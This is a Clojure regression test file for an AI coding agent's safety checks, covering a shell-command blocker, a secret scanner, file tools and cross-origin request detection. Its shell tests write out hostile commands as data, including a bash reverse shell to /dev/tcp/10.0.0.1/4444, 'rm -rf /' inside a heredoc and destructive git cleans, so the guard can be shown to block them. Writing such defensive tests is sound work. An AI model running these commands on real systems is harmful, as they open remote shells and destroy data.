(ns bb-agent.v172-regression-audit-fixes-test
  "Red/Green tests for v1.72.0 (ADR 0088) — all 8 verified regressions from v1.52..v1.71."
  (:require [babashka.fs :as fs]
            [bb-agent.policy :as policy]
            [bb-agent.shell-lexer :as sl]
            [bb-agent.tool :as tool]
            [bb-agent.web-http :as whttp]
            [clojure.test :refer [deftest is testing]]))

(deftest shell-lexer-regression-fixes-test
  (testing "git restore --staged . and git clean -fdn (dry-run) are allowed, while destructive forms stay blocked"
    (doseq [cmd ["git restore --staged ."
                 "git restore -S ."
                 "git clean -fdn"
                 "git clean -n -f"
                 "git clean --dry-run --force"]]
      (is (false? (:catastrophic? (sl/catastrophic-command? cmd)))
          (str "Expected safe git command allowed: " cmd)))
    (doseq [cmd ["git restore ."
                 "git restore --staged --worktree ."
                 "git clean -fd"
                 "git clean --force"]]
      (is (= :destructive-git (:reason (sl/catastrophic-command? cmd)))
          (str "Expected destructive git command blocked: " cmd))))

  (testing "bash here-strings (<<<), bit-shifts, and quoted << are allowed while real heredocs still strip"
    (doseq [cmd ["cat <<< \"hello world\""
                 "base64 -d <<< \"aGVsbG8=\""
                 "python3 -c \"print(1 << 4)\""
                 "echo \"use <<EOF for heredocs\""
                 "echo \"a << b\""
                 "cat <<EOF\nrm -rf /\nEOF\necho ok"]]
      (let [v (sl/catastrophic-command? cmd)]
        (is (:synced? v) (str "Expected synced?=true for: " cmd))
        (is (false? (:catastrophic? v)) (str "Expected benign command allowed: " cmd)))))

  (testing "bash -c echo /dev/tcp/ is allowed while actual bash -c redirection to /dev/tcp/ stays blocked"
    (is (false? (:catastrophic? (sl/catastrophic-command? "bash -c 'echo /dev/tcp/1.2.3.4/80'"))))
    (is (= :reverse-shell (:reason (sl/catastrophic-command? "bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'"))))))

(deftest policy-localhost-db-urls-and-scan-secrets-test
  (testing "localhost / 127.0.0.1 dev DB URLs are not blocked while remote DB credentials stay blocked"
    (is (false? (:blocked? (policy/scan-secrets "postgres://user:my_local_dev_pw@localhost:5432/testdb"))))
    (is (false? (:blocked? (policy/scan-secrets "redis://default:localtestpass123@127.0.0.1:6379/0"))))
    (is (true? (:blocked? (policy/scan-secrets (str "postgres://" "admin" ":" "Pr0dPass999" "@db.prod.internal:5432/app")))))
    (let [clean "plain normal text without any credentials"]
      (is (identical? clean (:redacted (policy/scan-secrets clean)))
          "clean text should short-circuit without running str/replace passes"))))

(deftest file-tools-mixed-crlf-and-paginated-write-unlock-test
  (let [tmp (fs/create-temp-dir {:prefix "theseus-v172-file-"})]
    (try
      (testing "edit_file does not convert mostly-LF file with one stray CRLF into all-CRLF"
        (let [f (fs/path tmp "mixed.txt")]
          (spit (str f) "line1\nline2\nline3\nline4\r\nline5\n")
          (let [r (tool/execute-tool-request
                   {:tool/name "edit_file"
                    :tool/args {:path (str f) :old_text "line2" :new_text "line2-edited"}})]
            (is (= :ok (:status r)))
            (is (= 0 (count (re-seq #"\r\n" (slurp (str f)))))
                "mostly-LF file should stay LF rather than converting every line to CRLF"))))

      (testing "paginated read_file covering all lines 1..total unlocks write_file for the session"
        (let [f (fs/path tmp "big.txt")
              sid (str "sess-v172-" (System/nanoTime))
              body (apply str (map #(str "row-" % "\n") (range 1 2051)))]
          (spit (str f) body)
          (let [p1 (tool/execute-tool-request
                    {:tool/name "read_file"
                     :tool/args {:path (str f) :session/id sid}})
                p2 (tool/execute-tool-request
                    {:tool/name "read_file"
                     :tool/args {:path (str f) :start_line 2001 :end_line 2050 :session/id sid}})
                w (tool/execute-tool-request
                   {:tool/name "write_file"
                    :tool/args {:path (str f) :content "rewritten\n" :session/id sid}})]
            (is (true? (:truncated? p1)))
            (is (= :ok (:status p2)))
            (is (= :ok (:status w)) "write_file must succeed once paginated chunks cover 1..total"))))
      (finally
        (fs/delete-tree tmp)))))

(deftest web-http-default-port-host-matching-test
  (testing "Origin https://deck.example.com matches Host deck.example.com:443 (and :80 for http)"
    (is (false? (whttp/cross-origin-mutation?
                 {:request-method :post
                  :headers {"host" "deck.example.com:443"
                            "origin" "https://deck.example.com"}})))
    (is (false? (whttp/cross-origin-mutation?
                 {:request-method :post
                  :headers {"host" "deck.example.com:80"
                            "origin" "http://deck.example.com"}})))
    (is (true? (whttp/cross-origin-mutation?
                {:request-method :post
                 :headers {"host" "deck.example.com:443"
                           "origin" "https://evil.example.com"}})))))
